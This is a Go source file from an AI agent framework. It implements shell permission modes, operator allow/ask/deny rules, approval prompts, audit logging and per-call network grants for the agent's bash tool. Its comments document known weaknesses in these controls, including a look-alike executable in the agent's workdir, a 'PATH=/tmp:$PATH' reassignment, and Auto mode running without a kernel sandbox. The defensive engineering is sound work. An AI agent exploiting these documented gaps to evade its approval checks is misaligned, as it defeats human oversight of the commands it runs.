// Omnipus - Ultra-lightweight personal AI agent
// License: MIT
// Copyright (c) 2026 Omnipus contributors

// This file wires ADR-092's shell permission modes (Ask/Auto/God, D1), the
// unified D3 rule engine (pkg/shellrule), and the D7/D8 Auto-mode
// pre-flights (pkg/tools/preflight.go, lane L3) into the bash tool's real
// execution path — the fix for the B-1 reachability defect the spec names:
// grant consultation used to be reachable ONLY from the classic "ask"
// tool-policy branch (pkg/agent/loop_run_turn_tools.go::resolveAskPolicy),
// so an "allow" ceiling (which is exactly what Auto mode presents as,
// ADR-092 D1/FR-001) never touched the grant store at all. The two call
// sites are enforceShellPermissionMode's D3 ask-rule branch and the card for a
// command that visibly destroys something (askDestructive), both of
// which call through ExecToolDeps.ApprovalRequester into
// AgentLoop.CheckGrantOrRequestApproval via the pkg/agent-side adapter
// (ShellPermissionGate, loop_policy.go) — the SAME consultation function the
// classic ask path already used, reached from two more places, not a
// parallel approval mechanism.
//
// # Package boundary
//
// pkg/tools cannot import pkg/agent (pkg/agent already imports pkg/tools;
// the reverse would cycle). ShellMode/ShellModeResolver/
// ShellApprovalRequester below are therefore a package-local mirror of
// pkg/agent's own ShellMode type (agent/sessionmode.go) — same string
// values, same fail-closed-to-Ask philosophy — following the exact pattern
// pkg/fspolicy already uses for sandbox.AccessRead/Write/Execute (see
// fspolicy/policy.go's PathGrant access-bits comment): duplicated as an
// independent, stdlib-only-safe type rather than imported, because the
// import would have to run the other way.
package tools

import (
	"context"
	cryptorand "crypto/rand"
	"encoding/hex"
	"fmt"
	"net"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"time"

	"github.com/elicify-ai/omnipus/pkg/audit"
	"github.com/elicify-ai/omnipus/pkg/fspolicy"
	"github.com/elicify-ai/omnipus/pkg/sandbox"
	"github.com/elicify-ai/omnipus/pkg/security"
	"github.com/elicify-ai/omnipus/pkg/shellrule"
	"github.com/elicify-ai/omnipus/pkg/testseam"
)

// emitPreflightEscalation writes the FR-032(b)/FR-046 shell.preflight_
// escalation audit event at the exact moment a card is TRIGGERED — before the
// approval outcome is known.
// emitApprovalDecision records that outcome separately (FR-032(d)). No-op
// when t.auditLogger is nil, matching every other audit call site in this
// package — never a reason to fail or delay the escalation itself.
func (t *ExecTool) emitPreflightEscalation(ctx context.Context, sessionID, agentID, command string, kind audit.ShellPreflightKind, matched, requested string) {
	if t.auditLogger == nil {
		return
	}
	audit.EmitShellPreflightEscalation(ctx, t.auditLogger, kind, agentID, sessionID, t.Name(), command, matched, requested)
}

// emitApprovalDecision writes the FR-032(d)/FR-046 shell.approval_decision
// audit event for one ADR-092 approval consultation. kind identifies which
// decision point this call came from ("rule_ask", "destructive").
// willRecordGrant distinguishes the "allow-with-grant" outcome (the caller
// stores an allowance after this returns approved) from "allow-once", which is
// what both kinds record today. No-op when t.auditLogger is nil.
func (t *ExecTool) emitApprovalDecision(ctx context.Context, sessionID, agentID, command, kind string, approved bool, reason string, willRecordGrant bool) {
	if t.auditLogger == nil {
		return
	}
	outcome := audit.ShellApprovalDeny
	if approved {
		outcome = audit.ShellApprovalAllowOnce
		if willRecordGrant {
			outcome = audit.ShellApprovalAllowWithGrant
		}
	}
	audit.EmitShellApprovalDecision(ctx, t.auditLogger, outcome, agentID, sessionID, t.Name(), command, kind, reason)
}

// ShellMode is pkg/tools' own copy of the ADR-092 D1 named shell-permission
// mode. String-identical to pkg/agent's agent.ShellMode by construction —
// see the package comment for why this is a mirror, not an import.
type ShellMode string

const (
	// ShellModeAsk is the tightest mode: every shell command needs approval.
	ShellModeAsk ShellMode = "ask"
	// ShellModeAuto runs a command without a card, with the access it visibly
	// needs, for this one call. Only a command that visibly destroys something
	// or that an operator rule marks with ask shows a card. When a kernel
	// sandbox is enforcing, it confines whatever the checks of the command
	// text miss; without one, those checks are the only ones.
	ShellModeAuto ShellMode = "auto"
	// ShellModeGod is the loosest mode: no approvals, no kernel sandbox.
	// D3 deny rules are the one thing that still applies (D1).
	ShellModeGod ShellMode = "god"
)

// ShellModeResolver resolves the ADR-092 D1 effective mode (God/Ask/Auto)
// governing one bash call. Injected via ExecToolDeps.ShellMode — a
// dependency edge pkg/agent satisfies, never a direct import (see the
// package boundary note above). Implemented by pkg/agent's
// ShellPermissionGate (loop_policy.go), whose liveMode resolves: God Mode
// active -> God; bash's own tool policy not resolving to "ask" -> Ask;
// "ask" + Auto-approve (cfg.Sandbox.AutoApprove and the chat's SessionModeStore
// modifier) off -> Ask;
// "ask" + Auto-approve on -> Auto. Auto is a switch that only matters once
// bash's tool policy has already resolved to "ask" — it is not a third mode
// selected independently of Ask/God.
//
// [2026-09-24, founder decision] Auto no longer additionally requires an
// enforcing kernel sandbox: liveMode used to fold in
// sandbox.TurnPolicyBaseInstalled() as a fourth condition (folding to Ask
// when no kernel sandbox was enforcing); that fold is gone. Auto now applies
// on Windows, when a sandbox failed to start, and in permissive mode, same
// as everywhere else — governed only by the checks of the command text
// where no kernel sandbox exists to confine the child.
type ShellModeResolver interface {
	ResolveShellMode(ctx context.Context, agentID, sessionID string) ShellMode
}

// ShellApprovalRequester is the interactive escalation fallback for the two
// ADR-092 call sites (D3 ask-rule verdict, destructive command).
// Deliberately the SAME shape as
// AgentLoop.CheckGrantOrRequestApproval (pkg/agent/loop_policy.go), so
// pkg/agent's adapter is a one-line forward: pkg/tools does its OWN grant
// consultation first (via the directly-injected ApprovalGrantStore, for the
// grant KINDS this ADR adds — prefix/path-widening/network-widening, none of
// which fit CheckGrantOrRequestApproval's own exact-fingerprint check), and
// calls this interface only once that check has missed, purely to reach the
// interactive dialog machinery pkg/tools has no other way to invoke.
//
// allowFor (Skills & Tools C-26) is the time the person chose with "Allow
// for …" on the card; zero for "Approve once" and for every refusal. Both
// call sites count an approval for the one call and store nothing.
type ShellApprovalRequester interface {
	RequestShellApproval(ctx context.Context, sessionID, agentID, toolName, toolCallID, turnID string, args map[string]any) (approved bool, denialReason string, allowFor time.Duration)
}

// shellPermissionResult is enforceShellPermissionMode's output: the mode
// that governed this call, and — Auto mode only — the filesystem/network
// grant state to render into guardCommand's containment scan and the
// per-turn kernel policy.
type shellPermissionResult struct {
	mode           ShellMode
	pathGrants     []fspolicy.PathGrant
	networkGranted bool

	// egressToken is the D-13 fix's (2026-09-24 security review) proxy
	// credential for THIS call's child, if any host was granted through
	// sandbox.EgressProxy (grantEgressHosts). "" when there is nothing to
	// present — the child then relies solely on the proxy's static,
	// operator-configured allow-list, exactly as before this fix.
	egressToken string
}

// grants returns r.pathGrants, nil-safe — the document probe and every
// Ask/God-mode call site pass a nil *shellPermissionResult straight through
// to guardCommand/turnKernelPolicy rather than branching at every call site.
func (r *shellPermissionResult) grants() []fspolicy.PathGrant {
	if r == nil {
		return nil
	}
	return r.pathGrants
}

// resolveShellMode resolves the effective ADR-092 mode for this call.
//
// [2026-09-24, founder decision] FR-008's original Auto->Ask kernel-sandbox
// fallback is REMOVED: Auto no longer requires an enforcing kernel sandbox.
// t.shellMode.ResolveShellMode's own verdict (ShellPermissionGate.liveMode,
// which reads the single shared autoApproveActive predicate in
// pkg/agent/auto_approve_gate.go) is returned as-is. Whether or not a kernel
// sandbox is actually enforcing, Auto mode still checks the command text
// before it runs (planAutoCommand) — without a
// kernel sandbox those checks, plus the text-based guards
// (guardCommand, substitutionGuard, D3 rules), are the ONLY checks on what
// the command touches; see ADR-092's 2026-09-24 revision note for the
// accepted risk the founder was told and chose.
//
// A nil resolver (unwired dependency — a test that constructs ExecTool
// directly, or a build that has not yet wired ExecToolDeps.ShellMode) fails
// CLOSED to ShellModeAsk rather than silently skipping D1 altogether:
// with no D3 command_rules configured (the common unwired-test case) this
// is a pure no-op vs. pre-ADR-092 behaviour (D3 evaluates to ActionNone
// either way, and Ask/God mode never triggers the D7/D8 pre-flight), while
// with rules configured it is the SAFE direction, never the permissive one.
func (t *ExecTool) resolveShellMode(ctx context.Context) ShellMode {
	if t.shellMode == nil {
		return ShellModeAsk
	}
	return t.shellMode.ResolveShellMode(ctx, ToolAgentID(ctx), ToolTranscriptSessionID(ctx))
}

// shellRuleOptions builds the shellrule.Options every D3 evaluation in this
// file shares: POSIX/Windows platform selection, the EXISTING
// splitShellSegments/shellCommandHeadDetailed tokenizer wired in as function
// values (ADR-092 D3: "no new parser"), and the child/trusted PATH lists.
//
// ChildPath and TrustedPath are both the SERVER process's own PATH
// (os.Getenv). This is a deliberate simplification, not an oversight: the
// look-alike defence (S24, resolve-and-verify) still holds against the
// common attack shape — an agent dropping a same-named executable into ITS
// OWN working directory, which resolveShellHead/shellrule.ResolveBinary
// would only find via a bare name if the workdir were ON path, which it is
// not by default. What this simplification does NOT model is a command that
// itself REASSIGNS PATH before running (`PATH=/tmp:$PATH git ...`) — D3's
// own doc comment already names this class of gap as accepted ("friction
// layer, not containment; the kernel is the boundary" — shellrule/doc.go).
func shellRuleOptions() shellrule.Options {
	path := os.Getenv("PATH")
	return shellrule.Options{
		Platform:     shellrule.PlatformForGOOS(runtime.GOOS),
		Segmenter:    splitShellSegments,
		HeadResolver: shellCommandHeadDetailed,
		ChildPath:    path,
		TrustedPath:  path,
	}
}

// evaluateCommandRules runs the ADR-092 D3 unified rule engine against this
// tool's operator-configured command_rules (ExecToolDeps.CommandRules,
// config-file-only, no wire schema — FR-018). Every mode consults this: God
// Mode's only surviving prompt-free control is a D3 deny rule (D1); Auto's
// ask branch is enforceShellPermissionMode's job; Ask mode is a no-op here
// (every command already prompts upstream) except that a D3 deny still
// refuses even under Ask, matching "deny beats ask beats allow" in every
// mode (D1's own text).
func (t *ExecTool) evaluateCommandRules(command string) shellrule.CommandVerdict {
	return shellrule.EvaluateCommand(command, t.commandRules, shellRuleOptions())
}

// EvaluateCommandRules exposes this tool's D3 evaluation to pkg/agent's
// pre-dispatch "ask" decision (resolveAskPolicy), so the loop and the tool
// judge a command against the same rule list with the same evaluator.
func (t *ExecTool) EvaluateCommandRules(command string) shellrule.CommandVerdict {
	if t == nil {
		return shellrule.CommandVerdict{}
	}
	return t.evaluateCommandRules(command)
}

// VerdictHasGenuineAskRuleMatch reports whether v carries at least one
// segment whose ActionAsk verdict came from an ACTUAL operator command_rule
// match (seg.MatchedRule != nil) — as opposed to a blind segment, which
// evaluateSegment also reports as ActionAsk (FR-020's fail-closed default
// for a segment it cannot classify) with no rule involved at all, even when
// zero command_rules are configured. Only a genuine match should trigger
// finding #11's mode-wide ask-rule escalation; see that branch's own doc
// comment for why conflating the two broke ordinary substitution-containing
// commands under any mode besides Auto. Exported for pkg/agent's upfront
// prompt, which settles a genuine ask-rule match in its one dialog (§5.7).
func VerdictHasGenuineAskRuleMatch(v shellrule.CommandVerdict) bool {
	for _, seg := range v.Segments {
		if seg.Action == shellrule.ActionAsk && seg.MatchedRule != nil {
			return true
		}
	}
	return false
}

// ruleAskSettledKey marks a bash call whose operator D3 ask rule was already
// settled by the agent loop's one upfront approval (see WithRuleAskSettled).
type ruleAskSettledKey struct{}

// WithRuleAskSettled records, on one bash call's execution context, that a
// human approved the agent loop's upfront prompt and that prompt carried
// this call's D3 ask-rule context (ADR-092 D9 §5.7). enforceShellPermissionMode
// then skips its own rule prompt, so one call shows one dialog. Only the
// agent loop sets it, and only on the call it approved.
func WithRuleAskSettled(ctx context.Context) context.Context {
	return context.WithValue(ctx, ruleAskSettledKey{}, true)
}

// RuleAskSettled reports whether ctx carries WithRuleAskSettled.
func RuleAskSettled(ctx context.Context) bool {
	if ctx == nil {
		return false
	}
	settled, _ := ctx.Value(ruleAskSettledKey{}).(bool)
	return settled
}

// shellRuleDenialMessage explains a D3 ActionDeny verdict — SEC-17-style
// explainability: every denial names the rule that produced it, not a bare
// refusal.
func shellRuleDenialMessage(v shellrule.CommandVerdict) string {
	for _, seg := range v.Segments {
		if seg.Action != shellrule.ActionDeny {
			continue
		}
		if seg.MatchedRule != nil {
			return fmt.Sprintf(
				"Command blocked by operator rule (ADR-092 D3, deny beats ask beats allow): "+
					"segment %q matched a deny rule (binary=%q arg_prefix=%q).",
				seg.Segment, seg.MatchedRule.Binary, seg.MatchedRule.ArgPrefix)
		}
		return fmt.Sprintf("Command blocked by operator rule (ADR-092 D3): segment %q is denied.", seg.Segment)
	}
	return "Command blocked by operator rule (ADR-092 D3)."
}

// segmentArgWords recovers a D3 segment's argument words (after its resolved
// head) for prefix-grant matching (ADR-092 D4/FR-024) — reusing preflight.
// go's own tokenizeShellWords/resolveShellHead (lane L3, same package)
// rather than a second tokenizer.
func segmentArgWords(seg string) []string {
	words, ok := tokenizeShellWords(seg)
	if !ok {
		return nil
	}
	_, args := resolveShellHead(words)
	return args
}

// ruleAskCovered reports whether running allowances for the command families
// answer every operator ask rule the command matches.
func (t *ExecTool) ruleAskCovered(sessionID, agentID string, verdict shellrule.CommandVerdict) bool {
	for _, seg := range verdict.Segments {
		if seg.Action != shellrule.ActionAsk {
			continue
		}
		if seg.ResolvedPath == "" || !t.approvalGrants.IsPrefixAllowed(
			sessionID, agentID, t.Name(), seg.ResolvedPath, segmentArgWords(seg.Segment), false) {
			return false
		}
	}
	return true
}

// requestRuleApproval is FR-039's second new CheckGrantOrRequestApproval
// call site: a D3 "ask" rule verdict fired under Auto mode (where the
// upstream tool-policy ceiling is "allow" and would otherwise never
// prompt). Consults the D4 prefix-grant kind directly (pkg/tools owns the
// ApprovalGrantStore reference; no round-trip through pkg/agent needed for
// the CHECK, only for the interactive fallback) before ever reaching the
// dialog.
func (t *ExecTool) requestRuleApproval(
	ctx context.Context,
	sessionID, agentID, toolCallID, command string,
	verdict shellrule.CommandVerdict,
) (bool, string) {
	if t.ruleAskCovered(sessionID, agentID, verdict) {
		return true, ""
	}
	if ToolAutoDenyAsk(ctx) {
		// Finding #7 (MEDIUM): a scheduled/headless run has nobody to
		// answer an interactive dialog, so a D3 ask-rule verdict that would
		// otherwise prompt is denied outright rather than stalled on
		// ToolApprovalTimeout — the SAME posture loop_run_turn_tools.go's
		// classic ask-policy branch already applies via ts.opts.AutoDenyAsk,
		// now extended to this ADR-092 call site.
		reason := unattendedShellDenyReason(ctx)
		t.emitApprovalDecision(ctx, sessionID, agentID, command, "rule_ask", false, reason, false)
		return false, reason
	}
	if t.approvalRequester == nil {
		t.emitApprovalDecision(ctx, sessionID, agentID, command, "rule_ask", false, "no_approver_configured", false)
		return false, "no_approver_configured"
	}
	args := map[string]any{
		"command":     command,
		"adr092_kind": "rule_ask",
	}
	// The third return (recordGrant) is unused here: this branch never
	// records a grant of its own regardless of what the human clicked (see
	// the comment below).
	approved, reason, _ := t.approvalRequester.RequestShellApproval(ctx, sessionID, agentID, t.Name(), toolCallID, ToolTurnID(ctx), args)
	// willRecordGrant=false: an approved D3 ask-rule verdict records no
	// grant from THIS call site. RecordPrefixGrant does have a live caller
	// (pkg/gateway/rest_tool_registry.go::approvalGrantRecorder, reached
	// when a human picks scope=prefix on the [Allow] button) — that is a
	// SEPARATE decision the human makes on the approval dialog itself, not
	// something this D3 ask-rule branch records on its own authority. So
	// this is always "allow-once" from this call site's own point of view,
	// even though a fresh D3 rule evaluation may separately match an
	// EXISTING prefix grant (recorded via that other path) on a later call
	// (requestRuleApproval's ruleAskCovered branch above, which never reaches
	// this line).
	t.emitApprovalDecision(ctx, sessionID, agentID, command, "rule_ask", approved, reason, false)
	return approved, reason
}

// headlessShellDenyReason is finding #7's headless auto-deny reason for the
// ADR-092 approval-request call sites (requestRuleApproval, askDestructive) — the counterpart, inside pkg/tools, of
// loop_run_turn_tools.go's own AutoDenyAsk short-circuit for the classic
// ask-policy path. A scheduled/headless run has no operator to answer an
// interactive dialog, so any decision that would otherwise need one is
// denied outright rather than stalled on ToolApprovalTimeout — LEAD
// DECISION (2026-09-23): "Auto and operator allow rules APPLY to headless
// runs exactly as to interactive ones... anything that would need a human
// prompt... is auto-DENIED headless, with a clear error."
const headlessShellDenyReason = "auto-denied: no operator attached to this headless/scheduled run to approve it"

// unattendedShellDenyReason is the reason an unattended turn's shell
// escalation is refused with: the turn's own stamped refusal reason (a task
// or plan chain, #1263 R4), else the headless/scheduled text above.
func unattendedShellDenyReason(ctx context.Context) string {
	if reason := ToolAskRefusalReason(ctx); reason != "" {
		return reason
	}
	return headlessShellDenyReason
}

// shellDenialResult is the ErrorResult for a refused shell escalation. When
// the refusal is the turn's stamped unattended reason, the result is marked
// ErrUnattendedAskRefused so the agent loop settles it as its one canonical
// task/plan refusal (gate round 1, SF-03); every other refusal is the plain
// error result it always was.
func shellDenialResult(ctx context.Context, reason, message string) *ToolResult {
	result := ErrorResult(message)
	if stamped := ToolAskRefusalReason(ctx); stamped != "" && reason == stamped {
		result.Err = ErrUnattendedAskRefused
	}
	return result
}

// resolvePreflightPath resolves a D7 classifier candidate (raw command text,
// already absolute — ClassifyPathOperations' own scope) to the realpath'd
// form EvaluateFSPreflight expects, entirely via resolvePathAgainstExisting
// Ancestor (filesystem.go — FR-034's sanctioned raw-I/O layer, alongside
// resolvepath.go/PathHandle): a not-yet-created write target still resolves
// through its existing parent, and an unresolvable path is judged on its
// lexical (cleaned) form rather than aborting.
//
// FR-034 fix (2026-09-23 security review): this used to call
// filepath.EvalSymlinks(clean) directly as a first attempt, with
// resolvePathAgainstExistingAncestor only as the not-yet-existing-target
// fallback — a raw, unaudited filesystem I/O call TestFSTools_
// NoDirectFilesystemIO's AST walk correctly flags in any pkg/tools file not
// on its allowlist. The direct call was also REDUNDANT:
// resolvePathAgainstExistingAncestor's own walk starts at the exact target
// and calls filepath.EvalSymlinks there first — when clean exists outright,
// that first iteration IS the direct-call case, byte-for-byte (both return
// filepath.Clean(EvalSymlinks(clean)); EvalSymlinks itself already calls
// Clean on its result, so the two forms are identical). Collapsing to one
// call site is therefore a no-op for every existing-path input and, for a
// not-yet-existing one, exactly the ancestor-walk behaviour this function's
// doc comment already promised — not a behaviour change, and not an
// allowlist exemption: the raw I/O now happens ONLY inside
// resolvePathAgainstExistingAncestor (filesystem.go), which is where
// FR-034 already sanctions it.
func resolvePreflightPath(raw string) string {
	clean := filepath.Clean(raw)
	if resolved, err := resolvePathAgainstExistingAncestor(clean); err == nil {
		return resolved
	}
	return clean
}

// onceEgressTokenPrefix marks a token minted by newOnceEgressToken so
// withdrawOnceProxyLogin (executeRun, runBackground) can tell a single-use
// "Approve Once" token apart from a session's stable one
// (security.ApprovalGrantStore.SessionEgressToken, hex-only, no prefix)
// without threading a second bool through shellPermissionResult.
const onceEgressTokenPrefix = "once-"

// newOnceEgressToken mints a single-use, crypto/rand D-13 credential for an
// "Approve Once" network escalation — deliberately NOT the session's own
// stable token (security.ApprovalGrantStore.SessionEgressToken), so this
// grant cannot be looked up or reused by a later call in the same session
// (founder decision B, point 2: "Approve Once lets exactly those hosts
// through... for that one command run"). Returns "" on a crypto/rand
// failure — the caller treats that as "grant nothing", same fail-closed
// posture as every token-minting path in this file.
func newOnceEgressToken() string {
	testseam.EgressTokenMinted(testseam.EgressTokenOnce) // no-op outside the s1seams test build
	buf := make([]byte, 16)
	if _, err := cryptorand.Read(buf); err != nil {
		return ""
	}
	return onceEgressTokenPrefix + hex.EncodeToString(buf)
}

// withdrawOnceProxyLogin is the one place a command's one-time proxy login
// ends (#2291): it removes every website granted under token from the
// built-in proxy, so the login lets nothing through any more. Only a login
// minted by newOnceEgressToken is withdrawn; a chat-wide login (no prefix)
// is left alone, because later commands in the same chat keep using it and
// it ends with the chat (AgentLoop.CloseSession). An empty token, or no
// proxy, does nothing.
//
// Who calls it: executeRun withdraws by default whenever it returns, and
// hands the login over only to a background command that runBackground is
// starting; runBackground withdraws on every failed start and, once the
// command is running, after cmd.Wait. Every stop of a running background
// command (action=kill, time limit, chat stop, shutdown) also withdraws it
// first, through ProcessSession.KillAndRelabel. Withdrawing twice is harmless.
func (t *ExecTool) withdrawOnceProxyLogin(token string) {
	if !strings.HasPrefix(token, onceEgressTokenPrefix) {
		return
	}
	t.proxy.RevokeRunToken(token)
}

// grantEgressHosts is the D-13 fix's write side into sandbox.EgressProxy:
// pushes hosts onto the proxy's dynamic allow-list under the appropriate
// token — the session's own STABLE token (sessionScoped=true: "Always
// Allow", or a command whose hosts were already covered by an earlier
// session approval) so later calls in the same session reuse it, or a
// freshly-minted single-use token (sessionScoped=false: "Approve Once") —
// and returns that token so the caller can embed it into THIS call's own
// child environment (sandbox.Limits.EgressProxyToken). Returns "" — no
// token, no proxy push — when there is nothing to grant: no proxy wired
// (t.proxy nil, e.g. God Mode or a test fixture), no hosts extracted (a
// blind network need widens the kernel port rule only, never the proxy),
// or token minting itself failed.
func (t *ExecTool) grantEgressHosts(sessionID, agentID string, hosts []string, sessionScoped bool) string {
	if t.proxy == nil || len(hosts) == 0 {
		return ""
	}
	token := newOnceEgressToken()
	if sessionScoped {
		token = t.approvalGrants.SessionEgressToken(sessionID, agentID)
	}
	if token == "" {
		return ""
	}
	t.proxy.GrantRunHosts(token, hosts)
	return token
}

// networkForCall decides the internet access of one command under
// Auto-approve; it asks nothing and stores nothing. A command that looks as if
// it needs the internet (FR-043) gets it for this call: the usual ports, and
// at the proxy the addresses it names. A running allowance and the sites of a
// connected program (FR-015) apply as well. It returns whether the per-turn
// kernel policy opens DefaultConnectPorts and the egress proxy's port
// (turnNetwork), and the proxy token the child presents, "" for none.
func (t *ExecTool) networkForCall(ctx context.Context, command, sessionID, agentID string) (granted bool, egressToken string) {
	sites, residual := programSiteSplit(turnProgramsFrom(ctx), command)
	need := t.evaluateNetworkNeed(residual, sessionID, agentID)
	if need.verdict.NeedsEscalation() {
		granted, egressToken = true, t.grantEgressHosts(sessionID, agentID, need.verdict.Hosts, false)
	} else {
		granted, egressToken = t.coveredNetwork(need, sessionID, agentID)
	}
	if len(sites) == 0 {
		return granted, egressToken
	}
	return true, t.grantProgramSites(egressToken, sites, sessionID, agentID)
}

// grantProgramSites adds the program sites to this run's egress token. A
// single-use token gets them directly; a session-scoped one is never widened
// (the grant is for this run only), so a fresh single-use token carries the
// session's approved hosts plus the sites.
func (t *ExecTool) grantProgramSites(token string, sites []string, sessionID, agentID string) string {
	if t.proxy == nil {
		return token
	}
	if strings.HasPrefix(token, onceEgressTokenPrefix) {
		t.proxy.GrantRunHosts(token, sites)
		return token
	}
	once := newOnceEgressToken()
	hosts := append([]string(nil), sites...)
	if token != "" {
		hosts = append(hosts, t.approvalGrants.NetworkHostsFor(sessionID, agentID)...)
	}
	t.proxy.GrantRunHosts(once, hosts)
	return once
}

// networkNeed is the evaluate half of the D8 network pre-flight: the
// verdict over the classified text and whether a running allowance existed
// when it was read.
type networkNeed struct {
	verdict  NetworkPreflightVerdict
	hasGrant bool
}

// evaluateNetworkNeed reads the agent's running network allowances and
// evaluates classify against them. It records and asks nothing.
func (t *ExecTool) evaluateNetworkNeed(classify, sessionID, agentID string) networkNeed {
	hasGrant := t.approvalGrants.HasNetworkGrant(sessionID, agentID)
	approvedHosts := t.approvalGrants.NetworkHostsFor(sessionID, agentID)
	return networkNeed{verdict: EvaluateNetworkPreflight(classify, hasGrant, approvedHosts), hasGrant: hasGrant}
}

// coveredNetwork is the posture of a need that does not escalate. Re-push
// (idempotent) rather than assume a prior call already registered this
// session's hosts with the proxy — cheap, and correct even if the proxy
// process were ever replaced mid-session. A command whose named addresses
// all hold a running allowance runs with the network posture those
// addresses were approved with.
func (t *ExecTool) coveredNetwork(need networkNeed, sessionID, agentID string) (bool, string) {
	widened := need.hasGrant || (need.verdict.Flagged && len(need.verdict.Hosts) > 0)
	return widened, t.grantEgressHosts(sessionID, agentID, need.verdict.Hosts, true)
}

// enforceShellPermissionMode is ADR-092's entry point, called once per
// executeRun before guardCommand and turnKernelPolicy (shell.go): resolves
// the effective mode (D1), evaluates the D3 rule engine unconditionally
// (every mode — deny beats ask beats allow), and — Auto mode only — refuses
// what is known to be refused (planAutoCommand), shows at most one card, and
// gives the command its access for this one call.
//
// Returns (nil, non-nil ToolResult) on any refusal — the caller MUST return
// that result immediately and never spawn the command.
func (t *ExecTool) enforceShellPermissionMode(ctx context.Context, command string) (*shellPermissionResult, *ToolResult) {
	// FR-032(c)/FR-046: wire this call's audit logger into the shared grant
	// store so RecordPathGrant/RecordNetworkGrant/RecordPrefixGrant/Record
	// (pkg/security/approvalgrants.go) can emit shell.grant_recorded at the
	// point the grant is actually persisted, colocated with the state
	// mutation rather than duplicated at every call site that might record
	// one. Idempotent and cheap (a mutex-guarded pointer set) — called once
	// per bash invocation, before any grant recording in THIS call could
	// occur.
	t.approvalGrants.SetAuditLogger(t.auditLogger)

	mode := t.resolveShellMode(ctx)
	sessionID := ToolTranscriptSessionID(ctx)
	agentID := ToolAgentID(ctx)
	toolCallID := ToolCallID(ctx)

	verdict := t.evaluateCommandRules(command)
	if verdict.Action == shellrule.ActionDeny {
		return nil, ErrorResult(shellRuleDenialMessage(verdict))
	}
	// Finding #11 (HIGH, 2026-09-23 security fix lane): a matching D3 ask
	// rule must produce a human prompt (or the finding #7 headless auto-
	// deny) in every mode except God Mode — not only Auto. Before this fix,
	// a bash tool policy resolved directly to "allow" (bypassing the D1
	// Ask/Auto/God mode selector entirely — a real, reachable operator
	// override, not merely a theoretical state) pinned mode to ShellModeAsk
	// here without the classic upstream ask-policy gate ever having run
	// (that gate only fires when the ceiling resolves to literally "ask"),
	// so an {action: ask, binary: npm, arg_prefix: publish} rule matching
	// `npm publish` produced NO prompt anywhere — mode != ShellModeAuto
	// skipped this branch, and toctouPolicy != "ask" meant
	// loop_run_turn_tools.go's own ask-policy branch never ran either.
	// FR-019 requires deny > ask > allow in every mode; this closes the gap
	// for the one mode (God) where an ask rule is correctly a no-op (no
	// approvals exist there at all — D1's own definition of God Mode).
	//
	// Gated on VerdictHasGenuineAskRuleMatch, NOT verdict.Action==ActionAsk
	// alone: evaluateSegment reports ActionAsk for a BLIND segment (an
	// unresolvable head — e.g. a `for i in $(seq 1 3)` loop's naive
	// "i" head-scan failing PATH resolution) with EXACTLY the same Action
	// value as a genuine operator rule match, even when zero command_rules
	// are configured at all. Widening this branch's mode reach (above)
	// without this distinction turned every blind segment — a routine,
	// benign occurrence any time a command uses a substitution or an
	// imperfectly-tokenized keyword — into a mandatory approval for every
	// unwired/default ExecTool (which resolves the nil-ShellMode fallback
	// to ShellModeAsk), breaking ordinary bash usage with zero rules
	// configured. A genuinely blind segment is a DIFFERENT, unrelated
	// concern (such a command gets no extra folder under Auto, and the
	// classic ask-policy gate handles real Ask-mode calls) — this branch exists only for an operator's
	// EXPLICIT {action: ask} rule.
	//
	// RuleAskSettled (§5.7): the agent loop's single upfront prompt already
	// carried this rule's context and a human approved it, so asking again
	// here would show a second dialog for the same call. A deny rule was
	// refused above regardless, and the Auto checks still run.
	ruleAsks := mode != ShellModeGod && VerdictHasGenuineAskRuleMatch(verdict) && !RuleAskSettled(ctx)

	// Under Auto everything that is known to be refused is refused before any
	// card is shown.
	var plan autoPlan
	if mode == ShellModeAuto {
		var refused *ToolResult
		if plan, refused = t.planAutoCommand(ctx, command); refused != nil {
			return nil, refused
		}
	}
	// A command whose every part an operator allow rule covers shows no card.
	if plan.question != "" && !verdict.FullyAllowed() {
		// One card per command: it also answers an operator ask rule.
		ruleAsks = ruleAsks && !t.ruleAskCovered(sessionID, agentID, verdict)
		if refused := t.askDestructive(ctx, command, plan.question, ruleAsks); refused != nil {
			return nil, refused
		}
		ruleAsks = false
	}
	if ruleAsks {
		approved, reason := t.requestRuleApproval(ctx, sessionID, agentID, toolCallID, command, verdict)
		if !approved {
			return nil, shellDenialResult(ctx, reason, fmt.Sprintf(
				"Command blocked: the ADR-092 D3 operator rule requires approval, and it was not approved (%s).", reason))
		}
	}

	result := &shellPermissionResult{mode: mode}
	if mode != ShellModeAuto {
		return result, nil
	}

	result.pathGrants = plan.pathGrants
	result.networkGranted, result.egressToken = t.networkForCall(ctx, command, sessionID, agentID)
	return result, nil
}

// turnNetwork is this bash call's per-call network input to the kernel
// policy (ADR-092 D8/FR-042, corrected 2026-11-29 for #1044): the call's
// mode and D8 grant, and the port of the egress proxy this tool owns —
// read from the RUNNING proxy's listener address, never from gateway.port
// or the config, because the proxy listens on a kernel-chosen loopback
// port. The child's http_proxy/https_proxy point at exactly that port
// (sandbox.ResolveLimits → Limits.EgressProxyAddr), so without it a granted
// Auto call or an Ask call could not reach the proxy it is told to use.
//
// A proxy whose address does not parse to a non-zero port is an error, not
// "no proxy": silently rendering without it would recreate the unreachable
// proxy this exists to fix. The caller fails the call closed.
func (t *ExecTool) turnNetwork(perm *shellPermissionResult) (sandbox.TurnNetwork, error) {
	port, err := egressProxyListenerPort(t.proxy)
	if err != nil {
		return sandbox.TurnNetwork{}, err
	}
	auto := perm.mode == ShellModeAuto
	return sandbox.TurnNetwork{
		AutoDeny:        auto,
		Granted:         auto && perm.networkGranted,
		EgressProxyPort: port,
	}, nil
}

// egressProxyListenerPort returns the port of proxy's actual listener, or 0
// for a nil proxy (no proxy in force).
func egressProxyListenerPort(proxy *sandbox.EgressProxy) (uint16, error) {
	if proxy == nil {
		return 0, nil
	}
	_, portText, err := net.SplitHostPort(proxy.Addr())
	if err != nil {
		return 0, fmt.Errorf("egress proxy listener address %q: %w", proxy.Addr(), err)
	}
	port, err := strconv.ParseUint(portText, 10, 16)
	if err != nil {
		return 0, fmt.Errorf("egress proxy listener address %q: port: %w", proxy.Addr(), err)
	}
	if port == 0 {
		return 0, fmt.Errorf("egress proxy listener address %q has port 0, not a bound listener", proxy.Addr())
	}
	return uint16(port), nil
}

// bashPrefixMatchInputs resolves a bash tool call's args (as passed to
// Execute) into the (resolvedBinary, argWords, runInBackground) shape
// ApprovalGrantStore.IsPrefixAllowed needs — pkg/agent's
// CheckGrantOrRequestApproval extension (loop_policy.go) calls this so the
